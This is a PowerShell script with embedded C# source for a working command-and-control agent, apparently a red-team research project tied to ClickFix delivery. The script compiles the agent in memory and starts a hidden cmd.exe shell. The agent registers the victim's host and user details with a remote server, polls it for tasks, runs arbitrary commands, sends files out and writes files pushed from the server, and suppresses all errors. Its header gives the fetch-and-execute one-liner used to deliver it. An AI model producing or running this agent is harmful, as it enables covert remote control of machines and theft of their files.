<#
.SYNOPSIS
    SuperSimpleC2 Agent - Research Project

.DESCRIPTION
    A minimal C2 agent for authorized security research and detection testing.
    Loads C# code in memory via CodeDom compilation and establishes a polling
    C2 channel with the server.

    Designed for ClickFix demonstration: the script is served over HTTP and
    executed in memory via `irm http://server:port/script.ps1 | iex`.

    Capabilities: command execution (persistent shell), file download
    (agent->server), file upload (server->agent).
    For authorized research and testing only.
#>

$ServerUrl = "__SERVER_URL__"

$CSharpCode = @"
using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Text;
using System.Threading;
using System.Web.Script.Serialization;

namespace SuperSimpleC2
{
    public class Agent
    {
        private static string _server;
        private static string _id;
        private static int _interval = 5000;

        // Persistent shell state
        private static Process _shell;
        private static StringBuilder _output = new StringBuilder();
        private static ManualResetEvent _outputReady = new ManualResetEvent(false);
        private static string _marker;

        // ------------------------------------------------------------------
        // Entry point
        // ------------------------------------------------------------------
        public static void Run(string serverUrl)
        {
            _server = serverUrl.TrimEnd('/');
            try
            {
                InitShell();
                Register();
                Loop();
            }
            catch { }
        }

        // ------------------------------------------------------------------
        // Persistent shell initialization
        // ------------------------------------------------------------------
        private static void InitShell()
        {
            var psi = new ProcessStartInfo
            {
                FileName               = "cmd.exe",
                UseShellExecute        = false,
                RedirectStandardInput  = true,
                RedirectStandardOutput = true,
                RedirectStandardError  = true,
                CreateNoWindow         = true,
                StandardOutputEncoding = Encoding.UTF8,
                StandardErrorEncoding  = Encoding.UTF8
            };

            _shell = new Process { StartInfo = psi };
            _shell.Start();

            _shell.OutputDataReceived += (s, e) =>
            {
                if (e.Data == null) return;
                if (e.Data == _marker)
                    _outputReady.Set();
                else
                    lock (_output) _output.AppendLine(e.Data);
            };

            _shell.ErrorDataReceived += (s, e) =>
            {
                if (e.Data == null) return;
                lock (_output) _output.AppendLine(e.Data);
            };

            _shell.BeginOutputReadLine();
            _shell.BeginErrorReadLine();

            // Flush the cmd.exe banner
            _marker = Guid.NewGuid().ToString("N");
            _outputReady.Reset();
            _shell.StandardInput.WriteLine("echo " + _marker);
            _outputReady.WaitOne(5000);
            lock (_output) _output.Clear();
        }

        // ------------------------------------------------------------------
        // Registration
        // ------------------------------------------------------------------
        private static void Register()
        {
            var js = CreateJsonSerializer();
            var info = new Dictionary<string, string>
            {
                { "hostname", Environment.MachineName },
                { "user",     Environment.UserName },
                { "os",       Environment.OSVersion.ToString() }
            };
            using (var wc = new WebClient())
            {
                wc.Headers[HttpRequestHeader.ContentType] = "application/json";
                string resp = wc.UploadString(_server + "/api/register",
                                              js.Serialize(info));
                var parsed = js.Deserialize<Dictionary<string, string>>(resp);
                _id = parsed["id"];
            }
        }

        // ------------------------------------------------------------------
        // JSON serialization
        // ------------------------------------------------------------------
        private static JavaScriptSerializer CreateJsonSerializer()
        {
            return new JavaScriptSerializer
            {
                MaxJsonLength = Int32.MaxValue,
                RecursionLimit = 100
            };
        }

        // ------------------------------------------------------------------
        // Main polling loop
        // ------------------------------------------------------------------
        private static void Loop()
        {
            var js = CreateJsonSerializer();
            while (true)
            {
                try
                {
                    using (var wc = new WebClient())
                    {
                        string resp = wc.DownloadString(
                            _server + "/api/tasks/" + _id);
                        var data = js.Deserialize<Dictionary<string, object>>(resp);
                        if (data != null && data.ContainsKey("tasks"))
                        {
                            var tasks = (ArrayList)data["tasks"];
                            foreach (Dictionary<string, object> t in tasks)
                                ExecTask(t, js);
                        }
                    }
                }
                catch { }
                Thread.Sleep(_interval);
            }
        }

        // ------------------------------------------------------------------
        // Task execution
        // ------------------------------------------------------------------
        private static void ExecTask(Dictionary<string, object> task,
                                     JavaScriptSerializer js)
        {
            string tid  = (string)task["id"];
            string type = (string)task["type"];

            try
            {
                switch (type)
                {
                    // ----------------------------------------------------------
                    // Command execution via persistent shell
                    // ----------------------------------------------------------
                    case "exec":
                    {
                        string cmd = (string)task["command"];
                        string output = RunCmd(cmd);
                        SendResult(js, tid, "exec", output);
                        break;
                    }

                    // ----------------------------------------------------------
                    // Download: agent -> server (exfiltrate)
                    // ----------------------------------------------------------
                    case "download":
                    {
                        string path = (string)task["path"];
                        if (!File.Exists(path))
                        {
                            SendResult(js, tid, "download",
                                "Error: file not found: " + path);
                            break;
                        }
                        byte[] bytes = File.ReadAllBytes(path);
                        string b64   = Convert.ToBase64String(bytes);
                        var payload = new Dictionary<string, string>
                        {
                            { "task_id",  tid },
                            { "filename", Path.GetFileName(path) },
                            { "data",     b64 }
                        };
                        using (var wc = new WebClient())
                        {
                            wc.Headers[HttpRequestHeader.ContentType] =
                                "application/json";
                            wc.UploadString(_server + "/api/submit_file/" + _id,
                                            js.Serialize(payload));
                        }
                        SendResult(js, tid, "download",
                            "Downloaded " + Path.GetFileName(path) +
                            " (" + bytes.Length + " bytes)");
                        break;
                    }

                    // ----------------------------------------------------------
                    // Upload: server -> agent (push)
                    // ----------------------------------------------------------
                    case "upload":
                    {
                        string filename = (string)task["filename"];
                        string dest     = (string)task["path"];
                        string b64;
                        using (var wc = new WebClient())
                        {
                            string resp = wc.DownloadString(
                                _server + "/api/serve_file/" + _id + "/" +
                                tid + "/" + Uri.EscapeDataString(filename));
                            var dl = js.Deserialize<Dictionary<string, string>>(resp);
                            b64 = dl["data"];
                        }
                        byte[] bytes = Convert.FromBase64String(b64);
                        File.WriteAllBytes(dest, bytes);
                        SendResult(js, tid, "upload",
                            "Uploaded " + filename + " -> " + dest +
                            " (" + bytes.Length + " bytes)");
                        break;
                    }

                    default:
                        SendResult(js, tid, type,
                            "Error: unknown task type: " + type);
                        break;
                }
            }
            catch (Exception ex)
            {
                SendResult(js, tid, type, "Error: " + ex.Message);
            }
        }

        // ------------------------------------------------------------------
        // Run command on the persistent shell
        // ------------------------------------------------------------------
        private static string RunCmd(string command)
        {
            if (_shell == null || _shell.HasExited)
                InitShell();

            _marker = Guid.NewGuid().ToString("N");
            _outputReady.Reset();
            lock (_output) _output.Clear();

            _shell.StandardInput.WriteLine(command);
            _shell.StandardInput.WriteLine("echo " + _marker);

            if (!_outputReady.WaitOne(30000))
            {
                lock (_output)
                    _output.AppendLine("[TIMEOUT - command may still be running]");
            }
            else
            {
                // Brief delay to let any stderr output arrive
                Thread.Sleep(100);
            }

            lock (_output)
                return _output.ToString();
        }

        // ------------------------------------------------------------------
        // Submit result back to server
        // ------------------------------------------------------------------
        private static void SendResult(JavaScriptSerializer js,
                                       string tid, string type, string result)
        {
            var payload = new Dictionary<string, string>
            {
                { "task_id", tid   },
                { "type",     type },
                { "result",   result }
            };
            using (var wc = new WebClient())
            {
                wc.Headers[HttpRequestHeader.ContentType] = "application/json";
                wc.UploadString(_server + "/api/results/" + _id,
                                js.Serialize(payload));
            }
        }
    }
}
"@

# ---------------------------------------------------------------------------
# Compile C# in memory and launch the agent
# ---------------------------------------------------------------------------
try
{
    $provider = New-Object Microsoft.CSharp.CSharpCodeProvider
    $params   = New-Object System.CodeDom.Compiler.CompilerParameters
    $params.GenerateInMemory = $true
    $params.CompilerOptions  = "/optimize"
    $params.ReferencedAssemblies.Add("System.dll")              | Out-Null
    $params.ReferencedAssemblies.Add("System.Core.dll")         | Out-Null
    $params.ReferencedAssemblies.Add("System.Web.Extensions.dll") | Out-Null

    $compileResult = $provider.CompileAssemblyFromSource($params, $CSharpCode)

    if ($compileResult.Errors.Count -gt 0)
    {
        return
    }

    $assembly = $compileResult.CompiledAssembly
    $agentType = $assembly.GetType("SuperSimpleC2.Agent")
    $agentType.GetMethod("Run").Invoke($null, @($ServerUrl))
}
catch
{
    # Silent failure
}
